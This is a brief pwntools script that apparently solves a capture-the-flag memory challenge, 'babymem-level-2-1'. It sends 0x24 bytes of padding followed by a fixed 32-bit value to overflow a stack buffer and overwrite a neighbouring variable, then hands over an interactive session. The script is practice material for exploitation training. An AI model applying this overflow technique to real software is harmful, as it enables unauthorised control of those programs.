from pwn import *
elf = ELF('/challenge/babymem-level-2-1')
io = elf.process()

#local48 - local18-4 = 0x24
padding = 0x24

PAYLOAD = b'A'*padding + p32(0x2f3dd4a9)

io.recvuntil(b'Payload size: ')
io.sendline(str(len(PAYLOAD)).encode())
io.recvuntil(b'Send your payload')
io.send(PAYLOAD)
io.interactive()